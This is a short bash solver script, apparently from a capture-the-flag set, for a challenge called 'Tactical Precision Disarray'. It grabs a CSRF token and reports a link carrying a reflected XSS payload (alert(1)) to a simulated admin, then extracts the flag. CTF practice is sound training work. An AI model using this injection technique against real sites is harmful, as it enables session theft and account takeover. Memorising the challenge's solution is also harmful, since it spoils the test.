#!/bin/bash
# SPDX-License-Identifier: BSD-3-Clause
PORT=30023

if [[ $1 == "local" ]]; then
  url='http://127.0.0.1:'$PORT
elif [[ $1 == "remote" ]] && [[ -z $2 ]]; then
  url='http://141.85.224.101:'$PORT
elif [[ $# -ne 2 ]]; then
  echo "Usage:"
  echo "$0 {local,remote}"
  echo "or"
  echo "$0 <ip> <port>"
  exit 1
else
  url='http://'$1':'$2
fi

# The form fields are pre-filled from GET parameters and their values are
# printed unescaped after Submit, so we report a link that fills field1
# with a script. The admin opens it, clicks Submit and the alert pops.
path='/?field1=%3Cscript%3Ealert(1)%3C%2Fscript%3E'

echo "Start exploit for Tactical Precision Disarray"
cookies=$(mktemp)
trap 'rm -f "$cookies"' EXIT

# Get a CSRF token and a player cookie.
csrf=$(curl -s -c "$cookies" "$url/report/" \
  | grep -o 'name="csrfmiddlewaretoken" value="[^"]*"' \
  | cut -d '"' -f 4)

flag=$(curl -s -b "$cookies" -c "$cookies" "$url/report/" \
  -H "Referer: $url/report/" \
  --data-urlencode "csrfmiddlewaretoken=$csrf" \
  --data-urlencode "path=$path" \
  | grep -o "SSS{[^}]*}")

echo "Flag is $flag"
echo "----------------------------"
[[ -n $flag ]]
